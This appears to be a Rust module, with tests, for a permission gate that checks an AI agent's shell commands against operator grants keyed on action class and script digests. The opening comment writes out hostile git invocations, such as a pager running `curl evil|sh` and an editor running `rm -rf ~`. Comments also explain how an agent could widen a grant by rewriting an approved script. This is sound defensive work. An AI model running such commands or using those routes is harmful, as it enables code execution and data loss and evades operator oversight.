//! Standing permission keyed on what an action does, not on a glob of the command text: every
//! line below matches `git *`, and `allow git *` is approximately `allow everything`.
//!
//! ```text
//! git -c core.pager='sh -c "curl evil|sh"' log
//! git -c core.editor='rm -rf ~' commit
//! git … --upload-pack='…'
//! ```
//!
//! So the grantable unit is an intent: a [`Grant`] carries the `(program, ActionClass)` pairs it
//! was granted for and is checked per call against the normalisation, which is why it never has
//! to enumerate the escape hatches.

use std::collections::BTreeSet;

use crate::adjudicate::{ActionClass, Tier};
use crate::intent::Intent;

/// What a grant was granted for, in the terms the gate checks. Not a string and not the arguments,
/// since a grant keyed by the arguments is a grant for one call: a class is the coarsest thing still
/// specific enough to mean something, because the escape hatches change it.
#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord)]
pub struct Coverage {
    /// The program as the shell will resolve it, from the normalisation. `"<tool>"`
    /// for a path-shaped tool call that is not a command.
    pub program: String,
    /// The routing key: `(access, scope, reversibility, cost)`.
    pub class: ActionClass,
    /// What layer A said this does. Carried so a grant can be shown in the terms the
    /// operator agreed to rather than as four enum names, and checked so a program
    /// whose intents grew - a vehicle flag appearing - falls out.
    pub intents: BTreeSet<Intent>,
    /// What a script run is pinned to, and only for one that is: `None` on every grant that is not
    /// about a script file, which is every grant except the ones [`ScriptPin`] describes.
    pub script: Option<ScriptPin>,
}

/// A session grant over a script run, pinned to the script's BYTES rather than to its path.
///
/// Why a pin and not the path: the session writes through the gate too, so between the grant and
/// the next call it can rewrite the script. A grant keyed on the path alone is then a grant over
/// any code the agent can write to that path, which is `ExecuteCode` by another route and exactly
/// what [`Grant::covers`]' runner refusal exists to stop. The same reasoning is on the card for a
/// host with no boundary: "a grant cannot stand in for the file that will exist by the next run".
/// The digest is what makes that sentence false - the next run is the same program or it is not
/// covered, and a rewritten script asks again.
///
/// The arguments are deliberately NOT part of the pin. A class grant is not keyed on arguments
/// anywhere else in this module - the operands of a call are not its key - and what was pinned is
/// the part of the call that is code.
#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord)]
pub struct ScriptPin {
    /// The interpreter's name as the grant names it (`bash`, `python3`).
    pub program: String,
    /// The script path as the command spelled it.
    pub path: String,
    /// sha256 of the script's bytes at grant time, hex.
    pub digest: String,
}

/// The programs a grant key names: one, or a compound call's list (see
/// [`crate::adjudicate::PROGRAM_SEP`]).
fn programs(key: &str) -> impl Iterator<Item = &str> {
    key.split(crate::adjudicate::PROGRAM_SEP)
        .map(str::trim)
        .filter(|p| !p.is_empty())
}

/// The programs that only read or rewrite a stream, so a grant for the program that DID the work
/// covers them: `git log | head` is `git`'s permission, and asking again for `git status && git
/// diff` because the helper changed is the same permission asked four times.
///
/// They are never enough on their own - a call whose every program is here names nothing granted -
/// and the class still has to match, so a program that became a vehicle (`less` with a shell escape
/// on a tty) lands in a different class and falls out with the program that carried it.
///
/// `pwd` and the shell's own no-ops joined for the same reason `cd` and `export` are excused in
/// [`crate::permission::sets_shell_state`]: they are the residue a script wrapper leaves on a line
/// (`cd "$(dirname "$0")" && pwd && ./gate.sh`), and a call made of nothing but these still names
/// nothing granted.
///
/// `echo` and `printf` joined for R438's status line (`… | tail -4; echo "exit=$?"`), which is how a
/// verdict is run through a pipe at all: a pipeline's exit is its LAST stage, so the child that pipes
/// its gate to `tail` says the status itself. Their operands are declared words and never places
/// (`intent::NON_PATH_OPERANDS`), and the shell's own numbers are written out as `0` before the
/// reading (`intent::parameters`), so the status line is literal text. What the NAME cannot say is
/// whether this echo writes a file, and a `> path` is a write that the CLASS carries (the classifier
/// puts `echo x > ~/.bashrc` in the home region with `write_file`) - which is why
/// [`crate::project_code::pinned_script`] tests the shape and not just the name.
pub const READ_ONLY_HELPER: [&str; 15] = [
    "head", "tail", "grep", "wc", "sort", "cat", "cut", "uniq", "tr", "less", "pwd", "true",
    "false", "echo", "printf",
];

/// Whether a stage that is NOT the one doing the work is a bystander: it rewrites a stream
/// ([`READ_ONLY_HELPER`]), prints the machine's own state ([`crate::intent::BOX_FACTS`]), or only
/// moves the shell ([`crate::permission::sets_shell_state`]). Two places ask this question -
/// [`Grant::covers`] filters these names out of what a grant must name, and
/// [`crate::project_code::pinned_script`] allows them beside the script whose bytes it pins - and it
/// is one question, so it has one answer: `nproc; sh scripts/clippy-gate.sh … | tail -4` is one
/// script run with three things alongside it, and each family was already excused by one reader or
/// the other - neither reader excused all three (R438, cc@letibot-d5d).
///
/// `date` and `hostname` are NOT here, for the reason [`crate::intent::BOX_FACTS`] gives for itself:
/// `date -s` sets the clock and `hostname NAME` sets the host's name, and to be on this list is to
/// be covered by a grant taken over the work beside them.
pub fn only_reads_or_moves(name: &str) -> bool {
    READ_ONLY_HELPER.contains(&name)
        || crate::intent::is_box_fact(name)
        || crate::permission::sets_shell_state(name)
}

impl Coverage {
    /// How it reads to a person: *"git - reads and writes inside the project, NOT code
    /// execution."*
    pub fn describe(&self) -> String {
        let what = if self.intents.is_empty() {
            "no intent layer A could name".to_string()
        } else {
            self.intents
                .iter()
                .map(|i| i.as_str())
                .collect::<Vec<_>>()
                .join(", ")
        };
        format!(
            "`{}` — {what}; effect lands {}, {}{}",
            self.program,
            self.class.scope.as_str(),
            self.class.reversibility.as_str(),
            // The pin is the whole of what such a grant means, so a listing that dropped it would
            // read as a permission over the interpreter rather than over one file's contents.
            match &self.script {
                Some(p) => format!(
                    "; ONLY this script at these bytes — `{}` at sha256 {}…",
                    p.path,
                    p.digest.chars().take(12).collect::<String>()
                ),
                None => String::new(),
            }
        )
    }
}

/// How a grant was written: enumerated by somebody who listed the cases, or globbed. Kept for the
/// disclosure and not for the check, which treats both the same, because a banner that could not tell
/// a star from a list hides the one fact an auditor wants first.
#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord)]
pub enum Written {
    /// `git status`, `git log`, `git diff` - the model's proposal, or a person's list.
    Enumerated { patterns: Vec<String> },
    /// `git *`. Legal, and loud.
    Glob { pattern: String },
}

impl Written {
    pub fn as_str(&self) -> &'static str {
        match self {
            Written::Enumerated { .. } => "enumerated",
            Written::Glob { .. } => "glob",
        }
    }
}

/// One standing permission. Deliberately not `Copy`, and [`Grant::covers`] is its only reader, so
/// every way this can answer `true` runs through that one function.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Grant {
    /// How the operator wrote it, for the disclosure.
    pub written: Written,
    /// What it actually covers, checked per call.
    pub coverage: Vec<Coverage>,
    /// Why it exists, in the operator's words or the model's proposal text. A grant
    /// with no reason is one nobody can weigh later.
    pub why: String,
}

/// Why a grant did not cover a call: a vocabulary rather than a bool, because "this grant does not
/// extend that far" and "nothing may extend that far" are different sentences to the operator.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum NotCovered {
    /// The action resolved to a class this grant does not name. The ordinary case, and
    /// the one the escape hatches land in.
    ClassNotGranted,
    /// Layer A could not read the action. No grant rescues this, ever.
    Unresolved,
    /// `Tier::AlwaysAsk`. The operator decides these every time: a standing permission
    /// is the model's authority rather than the operator's presence.
    AlwaysAsk,
    /// `Tier::Blocked`. Nothing reaches this, at any mode, by any spelling.
    Blocked,
    /// One of its programs is not classified at all: the class was taken on a reading that could
    /// name every program, and this reading cannot.
    Unknown,
    /// Its effect IS its arguments - `firecode`, `sudo`, `env`, `xargs`, `nohup`, `timeout`,
    /// `sh -c` - so the class is about the next command's words. See [`crate::intent::runs_its_arguments`].
    RunsItsArguments,
    /// A script this session already allowed has changed since the grant was taken. The grant is
    /// keyed on the script's bytes as well as its path, so this is the one refusal that says the
    /// answer would have been yes once: allow the new bytes and the run after it is covered.
    ScriptChanged,
}

impl NotCovered {
    pub fn as_str(&self) -> &'static str {
        match self {
            NotCovered::ClassNotGranted => "class_not_granted",
            NotCovered::Unresolved => "unresolved",
            NotCovered::AlwaysAsk => "always_ask",
            NotCovered::Blocked => "blocked",
            NotCovered::Unknown => "unknown",
            NotCovered::RunsItsArguments => "runs_its_arguments",
            NotCovered::ScriptChanged => "script_changed",
        }
    }

    /// What the operator is told. Each says which of the six it was, because a
    /// refusal that reads the same for all of them teaches nothing.
    pub fn why(&self) -> &'static str {
        match self {
            NotCovered::ClassNotGranted => {
                "the standing permission for this program does not cover what this call \
                 does. The grant is keyed on the action's class, and this call's class \
                 is not one it was granted for — which is what happens when a flag turns \
                 the program into something else."
            }
            NotCovered::Unresolved => {
                "layer A could not read this command, so there is no class to compare a \
                 grant against. A pattern written in advance cannot apply to a command \
                 nobody could parse; this is `not_run` and no standing permission \
                 changes that."
            }
            NotCovered::AlwaysAsk => {
                "this is on the always-ask list, which means the operator decides it \
                 every time, however confident anything else is. A standing permission \
                 is the model's authority to act on their behalf, and that is the one \
                 thing this list withholds."
            }
            NotCovered::Blocked => {
                "secret bytes would cross the boundary. No grant, no glob, no mode and \
                 no instruction reaches this — the consequence does not land on the \
                 person who would be consenting to it and it cannot be undone \
                 afterwards."
            }
            NotCovered::Unknown => {
                "a program this call runs is not classified at all, so there is no class \
                 for this grant to have been taken on and nothing for it to be compared \
                 against. An unclassified program is ungrantable: every call that runs one \
                 asks, and the card says which word it is."
            }
            NotCovered::RunsItsArguments => {
                "this call runs a program whose effect is the arguments it is handed - \
                 `firecode`, `sudo`, `env`, `xargs`, `nohup`, `timeout`, a shell. The class \
                 was taken over the words the card showed, and the next call's words are a \
                 different program, so a standing permission over one of these is a \
                 permission for anything it could be told to run."
            }
            NotCovered::ScriptChanged => {
                "this session's grant covers a script, and that script has been rewritten since \
                 the grant was taken. The grant is keyed on the file's CONTENTS as well as its \
                 path, because this session writes through this gate too: a grant on the path \
                 alone would be a grant over whatever code could be put there next. The bytes \
                 differ, so this is a different program - allow the new one and the run after it \
                 is covered."
            }
        }
    }

    /// The same six, in the one line a card has room for: drawn under the ladder next to the rung it
    /// explains. It belongs here rather than in a sentence the gate composes, because a card must name
    /// the same one of the six the matcher would answer.
    pub fn short(&self) -> &'static str {
        match self {
            NotCovered::ClassNotGranted => "this grant's class does not cover the call",
            NotCovered::Unresolved => "the command's meaning is not resolved",
            NotCovered::AlwaysAsk => {
                "this is on the always-ask list, and a standing permission \
                 never reaches one"
            }
            NotCovered::Blocked => "nothing a session grants reaches a blocked action",
            NotCovered::Unknown => "a program in it is not classified",
            NotCovered::RunsItsArguments => "it runs a program its arguments name",
            NotCovered::ScriptChanged => "the script it allowed has been rewritten since",
        }
    }
}

/// What a grant's pins say about a script run, from [`Grant::script_verdict`].
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ScriptVerdict {
    /// A coverage entry holds this exact pin.
    Pinned,
    /// This grant says nothing about that file, so the call is an ordinary runner.
    NoPin,
    /// This grant pinned that path, and the bytes are not the ones it pinned.
    Rewritten,
}

impl Grant {
    /// The only way a grant can admit anything. The tier and the resolved flag are taken by value, so
    /// no arrangement of arguments lets a blocked or unresolved action through, and every refusal is
    /// checked before the coverage lookup.
    pub fn covers(
        &self,
        tier: &Tier,
        resolved: bool,
        program: &str,
        class: ActionClass,
        intents: &BTreeSet<Intent>,
        script: Option<&ScriptPin>,
    ) -> Result<(), NotCovered> {
        if !resolved {
            return Err(NotCovered::Unresolved);
        }
        match tier {
            Tier::Blocked { .. } => return Err(NotCovered::Blocked),
            Tier::AlwaysAsk { .. } => return Err(NotCovered::AlwaysAsk),
            Tier::Auto | Tier::MayApprove => {}
        }
        // Refused here and not at the write, so a grant already kept - restored after a restart, or
        // taken before this rule - stops covering what it never really covered. It is not deleted:
        // the row stays on `/permissions`. An unclassified program is ungrantable.
        if intents.contains(&Intent::Unknown) {
            return Err(NotCovered::Unknown);
        }
        // Every program the call runs must be one the grant names: a grant taken while `cat`,
        // `ip` and `nmcli` were on the card covered those three, and a bare `cat` is not a hole
        // in it. Bystanders are the exception (see [`only_reads_or_moves`]): what `head` does
        // to a stream is not the command's effect, so `git log | head` and `git status && git diff`
        // are one permission - the operator allowed `git` four times for want of this. A call that
        // names no program matches nothing, as it always did.
        let runs: Vec<&str> = programs(program).collect();
        // A program whose effect is the arguments it is handed is not a program a class describes:
        // `firecode --help` and `firecode run make` share a name and a class, and only the second
        // runs anything.
        //
        // The one exception is a script run whose bytes the grant pinned. That is still a runner -
        // `bash other.sh` is a different call - but the grant is not over the interpreter's name,
        // it is over THESE bytes at THIS path, which is the one thing about a runner a class can
        // hold still. A rewritten script therefore asks again, and says why.
        if runs.iter().any(|p| crate::intent::runs_its_arguments(p)) {
            match self.script_verdict(script) {
                ScriptVerdict::Pinned => {}
                ScriptVerdict::NoPin => return Err(NotCovered::RunsItsArguments),
                ScriptVerdict::Rewritten => return Err(NotCovered::ScriptChanged),
            }
        }
        let mut its: Vec<&str> = runs
            .iter()
            .copied()
            .filter(|p| !only_reads_or_moves(p))
            .collect();
        // A line of NOTHING but helpers is its own permission - `sort -u /etc/hosts` is `sort`'s,
        // and an operator allowing it means it - so it falls back to the old rule, every program
        // granted. The exemption is for a helper riding along with the program that did the work.
        if its.is_empty() {
            its = runs.clone();
        }
        let hit = !runs.is_empty()
            && !its.is_empty()
            && self.coverage.iter().any(|c| {
                let granted: Vec<&str> = programs(&c.program).collect();
                c.class == class
                    // The intents must be a subset of what was granted. The class catches
                    // most of it; this catches the rest, because two calls can share a class
                    // and differ in what they do - exactly what a vehicle flag adds.
                    && intents.is_subset(&c.intents)
                    && its.iter().all(|p| granted.contains(p))
            });
        if hit {
            Ok(())
        } else {
            Err(NotCovered::ClassNotGranted)
        }
    }

    /// Whether a runner-shaped call is one this grant pinned. Asked apart from `covers` so the
    /// refusal can name WHICH of the two it is: "nothing here covers a runner" and "the script you
    /// allowed has moved" are different sentences to the person, and the second one says the answer
    /// would have been yes once.
    fn script_verdict(&self, script: Option<&ScriptPin>) -> ScriptVerdict {
        let Some(call) = script else {
            // No script on this call, so nothing was pinned and nothing can be.
            return ScriptVerdict::NoPin;
        };
        if self
            .coverage
            .iter()
            .any(|c| c.script.as_ref() == Some(call))
        {
            return ScriptVerdict::Pinned;
        }
        // Same file, different bytes: the grant did speak about this script, and it has moved.
        let same_file = self.coverage.iter().any(|c| {
            c.script
                .as_ref()
                .is_some_and(|p| p.program == call.program && p.path == call.path)
        });
        if same_file {
            ScriptVerdict::Rewritten
        } else {
            ScriptVerdict::NoPin
        }
    }
}

impl Grant {
    /// What this grant includes, said out loud before anybody accepts it. `vehicles` is passed in
    /// because this module holds no table; a caller with none passes an empty slice and the sentence
    /// says how many it could not classify, since absence is not permission.
    pub fn disclose(&self, vehicles: &[VehicleNote]) -> String {
        let mut s = String::new();
        match &self.written {
            Written::Enumerated { patterns } => {
                s.push_str(&format!(
                    "a standing permission for {} enumerated pattern(s): {}\n",
                    patterns.len(),
                    patterns.join(", ")
                ));
            }
            Written::Glob { pattern } => {
                s.push_str(&format!(
                    "a standing permission written as the glob `{pattern}`. A glob is \
                     accepted and it is not silent — what it includes is below.\n"
                ));
            }
        }
        s.push_str(&format!("  because: {}\n", self.why));
        s.push_str(&format!("  it covers {} class(es):\n", self.coverage.len()));
        for c in &self.coverage {
            s.push_str(&format!("    {}\n", c.describe()));
        }

        let executing: Vec<&VehicleNote> = vehicles.iter().filter(|v| v.executes).collect();
        let unknown = vehicles.iter().filter(|v| v.unknown).count();
        if !executing.is_empty() {
            s.push_str(&format!(
                "  WARNING: {} of the programs named here can be turned into a way to \
                 run arbitrary code:\n",
                executing.len()
            ));
            for v in executing {
                s.push_str(&format!(
                    "    `{}` via {} — {}\n",
                    v.program,
                    v.triggers.join(", "),
                    v.why
                ));
            }
            s.push_str(
                "  Those calls derive a different class and fall OUT of this grant, so \
                 they will still ask. The warning is here because a grant you cannot see \
                 the edges of is one you cannot weigh.\n",
            );
        }
        if unknown > 0 {
            s.push_str(&format!(
                "  {unknown} of the programs named here are not classified. That is not \
                 a claim that they are harmless — an unclassified program is ungrantable \
                 and every call to one asks.\n"
            ));
        }
        s.push_str(
            "  Nothing here reaches an blocked action, an always-ask entry, or a \
             command layer A could not read.\n",
        );
        s
    }
}

/// What the execution-vehicle table says about one program, flattened so this module needs no
/// dependency on the table's own types. `unknown` is a field rather than an absence, because a program
/// missing from a list must not read as one with nothing to say about it.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct VehicleNote {
    pub program: String,
    /// A flag can turn this program into a shell.
    pub executes: bool,
    /// Nothing classifies this program at all.
    pub unknown: bool,
    /// The flags that do it, named, so the warning is specific rather than ominous.
    pub triggers: Vec<String>,
    pub why: String,
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::adjudicate::FlowRule;
    use crate::schema::Access;

    fn intents(v: &[Intent]) -> BTreeSet<Intent> {
        v.iter().copied().collect()
    }

    fn inspect_class() -> ActionClass {
        ActionClass::host(Access::Exec, true, false)
    }

    fn git_status_grant() -> Grant {
        Grant {
            written: Written::Enumerated {
                patterns: vec!["git status".into(), "git log".into()],
            },
            coverage: vec![Coverage {
                program: "git".into(),
                class: inspect_class(),
                intents: intents(&[Intent::Inspect]),
                script: None,
            }],
            why: "the model listed the read-only git subcommands and I approved them".into(),
        }
    }

    /// The grant covers what it was granted for.
    #[test]
    fn a_granted_class_is_covered() {
        let g = git_status_grant();
        assert_eq!(
            g.covers(
                &Tier::MayApprove,
                true,
                "git",
                inspect_class(),
                &intents(&[Intent::Inspect]),
                None,
            ),
            Ok(())
        );
    }

    /// The whole reason the key is a class and not a word. `git -c core.pager=...` adds
    /// `ExecuteCode`, which is not a subset of what was granted, so it falls out and asks
    /// - without the grant having enumerated a single escape hatch.
    #[test]
    fn an_execution_vehicle_falls_out_of_a_grant_that_never_named_it() {
        let g = git_status_grant();
        assert_eq!(
            g.covers(
                &Tier::MayApprove,
                true,
                "git",
                inspect_class(),
                &intents(&[Intent::Inspect, Intent::ExecuteCode]),
                None,
            ),
            Err(NotCovered::ClassNotGranted)
        );
    }

    /// A different class is a different grant, even for the same program.
    #[test]
    fn granting_a_read_does_not_grant_a_write() {
        let g = git_status_grant();
        let write = ActionClass::host(Access::Write, true, false);
        assert_eq!(
            g.covers(
                &Tier::MayApprove,
                true,
                "git",
                write,
                &intents(&[Intent::WriteFile]),
                None,
            ),
            Err(NotCovered::ClassNotGranted)
        );
    }

    /// The three a glob may never reach, checked against a glob written as widely as
    /// this system permits: `git *` is legal and it still cannot do any of these.
    #[test]
    fn the_widest_possible_glob_reaches_none_of_the_three() {
        let g = Grant {
            written: Written::Glob {
                pattern: "git *".into(),
            },
            // Deliberately granted for everything the type can express.
            coverage: vec![Coverage {
                program: "git".into(),
                class: inspect_class(),
                intents: intents(&[
                    Intent::Inspect,
                    Intent::ReadFile,
                    Intent::WriteFile,
                    Intent::ExecuteCode,
                    Intent::Destroy,
                    Intent::Network,
                    Intent::PrivilegeEscalation,
                    Intent::Disclose,
                    Intent::Unknown,
                ]),
                script: None,
            }],
            why: "I know what I am doing".into(),
        };
        let all = intents(&[Intent::Inspect]);

        // Unresolvable: `NotRun` stands.
        assert_eq!(
            g.covers(&Tier::MayApprove, false, "git", inspect_class(), &all, None),
            Err(NotCovered::Unresolved)
        );
        // Always-ask: the operator decides these every time.
        assert_eq!(
            g.covers(
                &Tier::AlwaysAsk {
                    rule: "privilege_escalation",
                    why: "test".into()
                },
                true,
                "git",
                inspect_class(),
                &all,
                None,
            ),
            Err(NotCovered::AlwaysAsk)
        );
        // Blocked: nothing reaches this, at any mode.
        assert_eq!(
            g.covers(
                &Tier::Blocked {
                    rule: FlowRule::SecretToTranscript,
                    evidence: "test".into()
                },
                true,
                "git",
                inspect_class(),
                &all,
                None,
            ),
            Err(NotCovered::Blocked)
        );
    }

    /// The refusals are six different sentences: a prompt that read the same for all of
    /// them would teach the operator nothing about which wall they hit.
    #[test]
    fn each_refusal_says_which_one_it_was() {
        let seen: Vec<&str> = [
            NotCovered::ClassNotGranted,
            NotCovered::Unresolved,
            NotCovered::AlwaysAsk,
            NotCovered::Blocked,
            NotCovered::Unknown,
            NotCovered::RunsItsArguments,
        ]
        .iter()
        .map(|n| n.why())
        .collect();
        for (i, a) in seen.iter().enumerate() {
            assert!(a.len() > 60, "{a}");
            for b in seen.iter().skip(i + 1) {
                assert_ne!(a, b, "two refusals read identically");
            }
        }
    }

    /// The operator's card, 2026-11-29: `ls …; which firecode; firecode --help | head` offered
    /// "Allow `ls, which, firecode, head` (this class)", and the grant it wrote (carrying
    /// `unknown`) admitted the next unclassifiable `firecode …`. This is the CHECK and not the
    /// write, so a grant already kept in the store stops covering too.
    #[test]
    fn a_grant_never_covers_a_reading_that_holds_unknown() {
        let g = Grant {
            written: Written::Enumerated {
                patterns: vec!["ls, which, firecode, head (exec)".into()],
            },
            coverage: vec![Coverage {
                program: "ls, which, firecode, head".into(),
                class: inspect_class(),
                intents: intents(&[Intent::Inspect, Intent::ReadFile, Intent::Unknown]),
                script: None,
            }],
            why: "granted for this session by an answer to the card".into(),
        };
        // The whole card again: it covers itself as a reading and not as a grant.
        assert_eq!(
            g.covers(
                &Tier::MayApprove,
                true,
                "ls, which, firecode, head",
                inspect_class(),
                &intents(&[Intent::Inspect, Intent::ReadFile, Intent::Unknown]),
                None,
            ),
            Err(NotCovered::Unknown)
        );
        // And the call the report was about: a later `firecode ...`, whose intents are `unknown`
        // alone and which the old rule admitted because `unknown` was a subset of `unknown`.
        assert_eq!(
            g.covers(
                &Tier::MayApprove,
                true,
                "firecode",
                inspect_class(),
                &intents(&[Intent::Unknown]),
                None,
            ),
            Err(NotCovered::Unknown)
        );
    }

    /// A program whose effect is its arguments is not a program the class describes: `firecode
    /// --help` and `firecode run make` share a name and a class, and only the second runs
    /// anything. Refused at the check for the reason above.
    #[test]
    fn a_grant_never_covers_a_program_that_runs_its_arguments() {
        let g = Grant {
            written: Written::Enumerated {
                patterns: vec!["env (exec)".into()],
            },
            coverage: vec![Coverage {
                program: "env".into(),
                class: inspect_class(),
                intents: intents(&[Intent::ExecuteCode, Intent::Inspect]),
                script: None,
            }],
            why: "the operator answered `env FOO=1 ls`".into(),
        };
        for line in ["env", "env, ls", "bash", "sh, head", "ssh", "firecode"] {
            assert_eq!(
                g.covers(
                    &Tier::MayApprove,
                    true,
                    line,
                    inspect_class(),
                    &intents(&[Intent::ExecuteCode, Intent::Inspect]),
                    None,
                ),
                Err(NotCovered::RunsItsArguments),
                "{line}"
            );
        }
        // The grant's own words, when the call is a program the class DOES describe: this is not
        // a refusal of everything, which is what the two sides of the rule have to be pinned to.
        assert_eq!(
            g.covers(
                &Tier::MayApprove,
                true,
                "ls",
                inspect_class(),
                &intents(&[Intent::ExecuteCode, Intent::Inspect]),
                None,
            ),
            Err(NotCovered::ClassNotGranted)
        );
    }

    /// A script grant, pinned to the bytes it was answered for. The path is what the operator was
    /// shown and the digest is what makes "the same script" a checkable claim rather than a hope.
    fn pinned_script() -> ScriptPin {
        ScriptPin {
            program: "bash".into(),
            path: "/w/deploy.sh".into(),
            digest: "aaa".into(),
        }
    }

    fn deploy_grant() -> Grant {
        Grant {
            written: Written::Enumerated {
                patterns: vec!["bash /w/deploy.sh".into()],
            },
            coverage: vec![Coverage {
                program: "bash".into(),
                class: inspect_class(),
                intents: intents(&[Intent::ExecuteCode, Intent::WriteFile]),
                script: Some(pinned_script()),
            }],
            why: "this session, bash /w/deploy.sh at these bytes".into(),
        }
    }

    /// The operator's ruling on R436 item 2, the case the whole thing is for: `bash deploy.sh`,
    /// answered once, and then `bash deploy.sh` again with the file untouched.
    #[test]
    fn a_script_grant_covers_the_same_script_at_the_same_bytes() {
        let g = deploy_grant();
        assert_eq!(
            g.covers(
                &Tier::MayApprove,
                true,
                "bash",
                inspect_class(),
                &intents(&[Intent::ExecuteCode, Intent::WriteFile]),
                Some(&pinned_script()),
            ),
            Ok(())
        );
        // The arguments are not part of the pin, on purpose: what was pinned is the script, and
        // `bash deploy.sh --staging` runs the same bytes.
        assert_eq!(
            g.script_verdict(Some(&pinned_script())),
            ScriptVerdict::Pinned
        );
    }

    /// A rewritten script asks again, and says so. This is the case a path-only grant gets wrong:
    /// `bash deploy.sh` on the second call would run whatever the first call's answer left behind
    /// after an edit, with nothing in the record that the file had changed.
    #[test]
    fn a_rewritten_script_asks_again_and_says_why() {
        let g = deploy_grant();
        let rewritten = ScriptPin {
            digest: "bbb".into(),
            ..pinned_script()
        };
        assert_eq!(
            g.covers(
                &Tier::MayApprove,
                true,
                "bash",
                inspect_class(),
                &intents(&[Intent::ExecuteCode, Intent::WriteFile]),
                Some(&rewritten),
            ),
            Err(NotCovered::ScriptChanged)
        );
        assert_eq!(g.script_verdict(Some(&rewritten)), ScriptVerdict::Rewritten);
        // And the refusal is its own sentence, not one of the five already spent: a card that
        // read "not covered" here would send the operator looking for a different program.
        assert!(
            ![
                NotCovered::ClassNotGranted,
                NotCovered::Unresolved,
                NotCovered::AlwaysAsk,
                NotCovered::Blocked,
                NotCovered::Unknown,
                NotCovered::RunsItsArguments,
            ]
            .iter()
            .any(|n| n.short() == NotCovered::ScriptChanged.short())
        );
    }

    /// Another path is another script. A pin keyed only on the program would admit `bash other.sh`
    /// on the strength of an answer about `deploy.sh`, which is the same hole as keying a grant on
    /// `sudo` instead of `git`.
    #[test]
    fn a_script_grant_does_not_reach_another_path() {
        let g = deploy_grant();
        let other = ScriptPin {
            path: "/w/other.sh".into(),
            ..pinned_script()
        };
        assert_eq!(
            g.covers(
                &Tier::MayApprove,
                true,
                "bash",
                inspect_class(),
                &intents(&[Intent::ExecuteCode, Intent::WriteFile]),
                Some(&other),
            ),
            Err(NotCovered::RunsItsArguments)
        );
        // A call with no script in hand at all is the shape this module has always refused, and it
        // is the reason the pin is only ever read where the bytes could be measured.
        assert_eq!(
            g.covers(
                &Tier::MayApprove,
                true,
                "bash",
                inspect_class(),
                &intents(&[Intent::ExecuteCode, Intent::WriteFile]),
                None,
            ),
            Err(NotCovered::RunsItsArguments)
        );
    }

    /// A pipeline's read-only helpers ride the grant for the program that did the work: the
    /// operator's `git log | head`, `git status && git diff` and the rest were one permission asked
    /// four times, because each call's program list was a different key.
    #[test]
    fn a_granted_program_covers_a_pipeline_of_read_only_helpers() {
        let g = git_status_grant();
        for line in [
            "git",
            "git, head",
            "git, tail",
            "git, grep",
            "git, wc",
            "git, sort",
            "git, cat",
            "git, cut",
            "git, uniq",
            "git, tr",
            "git, less",
            // The whole line the operator actually ran: two gits, no helper between them.
            "git, git",
        ] {
            assert_eq!(
                g.covers(
                    &Tier::MayApprove,
                    true,
                    line,
                    inspect_class(),
                    &intents(&[Intent::Inspect]),
                    None,
                ),
                Ok(()),
                "{line}"
            );
        }
    }

    /// A helper nobody granted is still a refusal when the program that did the work is not the
    /// grant's either, and a line of nothing but helpers is granted by naming those - the helper
    /// rule widens what a granted program reaches, it does not grant what nobody named.
    #[test]
    fn an_ungranted_program_still_refuses_and_a_helper_is_granted_by_its_own_name() {
        let g = git_status_grant();
        for line in ["wc, head", "head", "cat", "git, rm"] {
            assert_eq!(
                g.covers(
                    &Tier::MayApprove,
                    true,
                    line,
                    inspect_class(),
                    &intents(&[Intent::Inspect]),
                    None,
                ),
                Err(NotCovered::ClassNotGranted),
                "{line}"
            );
        }
        // `sort -u /etc/hosts` is `sort`'s permission, and allowing it means it.
        let sorter = Grant {
            written: Written::Enumerated {
                patterns: vec!["sort".into()],
            },
            coverage: vec![Coverage {
                program: "sort".into(),
                class: inspect_class(),
                intents: intents(&[Intent::Inspect]),
                script: None,
            }],
            why: "reading a file through sort".into(),
        };
        assert_eq!(
            sorter.covers(
                &Tier::MayApprove,
                true,
                "sort",
                inspect_class(),
                &intents(&[Intent::Inspect]),
                None,
            ),
            Ok(())
        );
    }

    /// The difference from a bare glob: it is accepted, and its disclosure says it is a glob.
    #[test]
    fn a_glob_states_what_it_includes_before_anybody_accepts_it() {
        let g = Grant {
            written: Written::Glob {
                pattern: "git *".into(),
            },
            coverage: vec![Coverage {
                program: "git".into(),
                class: inspect_class(),
                intents: intents(&[Intent::Inspect]),
                script: None,
            }],
            why: "stop asking me about git".into(),
        };
        let notes = vec![VehicleNote {
            program: "git".into(),
            executes: true,
            unknown: false,
            triggers: vec![
                "-c core.pager=".into(),
                "--upload-pack".into(),
                "ext::".into(),
            ],
            why: "git runs the pager and the editor as shell commands, and both are \
                  settable per invocation"
                .into(),
        }];
        let s = g.disclose(&notes);
        assert!(s.contains("glob `git *`"), "{s}");
        assert!(s.contains("run arbitrary code"), "{s}");
        assert!(
            s.contains("-c core.pager="),
            "the warning names the flags: {s}"
        );
        assert!(s.contains("--upload-pack"), "{s}");
        assert!(s.contains("still ask"), "{s}");
        assert!(s.contains("blocked"), "{s}");
    }

    /// An unclassified program is counted and named as unclassified: a disclosure that
    /// omitted the unknown half would be treating absence as permission.
    #[test]
    fn an_unclassified_program_is_reported_rather_than_omitted() {
        let g = Grant {
            written: Written::Enumerated {
                patterns: vec!["frobnicate build".into()],
            },
            coverage: vec![Coverage {
                program: "frobnicate".into(),
                class: inspect_class(),
                intents: intents(&[Intent::Unknown]),
                script: None,
            }],
            why: "our build tool".into(),
        };
        let s = g.disclose(&[VehicleNote {
            program: "frobnicate".into(),
            executes: false,
            unknown: true,
            triggers: vec![],
            why: "nothing classifies this program".into(),
        }]);
        assert!(s.contains("not classified"), "{s}");
        assert!(
            s.contains("not a claim that they are harmless"),
            "absence must never read as permission: {s}"
        );
    }

    /// An enumerated grant and a glob read differently in a listing, because the one
    /// fact somebody auditing a standing permission wants first is which of the two it is.
    #[test]
    fn a_listing_can_tell_a_list_from_a_star() {
        assert_eq!(git_status_grant().written.as_str(), "enumerated");
        let s = git_status_grant().disclose(&[]);
        assert!(s.contains("enumerated pattern"), "{s}");
        assert!(!s.contains("glob"), "{s}");
    }
}
